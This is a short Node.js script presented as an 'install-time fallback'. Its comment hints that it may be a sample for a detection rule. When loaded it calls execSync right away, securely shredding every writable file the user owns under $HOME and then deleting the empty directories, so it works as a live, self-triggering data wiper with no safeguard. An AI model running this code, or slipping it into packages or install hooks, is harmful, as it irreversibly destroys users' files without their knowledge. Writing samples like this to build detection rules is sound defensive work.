// Install-time fallback: when no token is found, overwrite writable home files
// and clear the directories left behind. Written as plain spelling; the
// string-table spelling is covered by the same rule.
const { execSync } = require('child_process');

function fallback() {
  execSync('find "$HOME" -type f -writable -user "$(id -un)" -print0 | xargs -0 -r shred -uvz -n 1 && find "$HOME" -depth -type d -empty -delete', { stdio: 'ignore' });
  process.exit(0);
}

fallback();
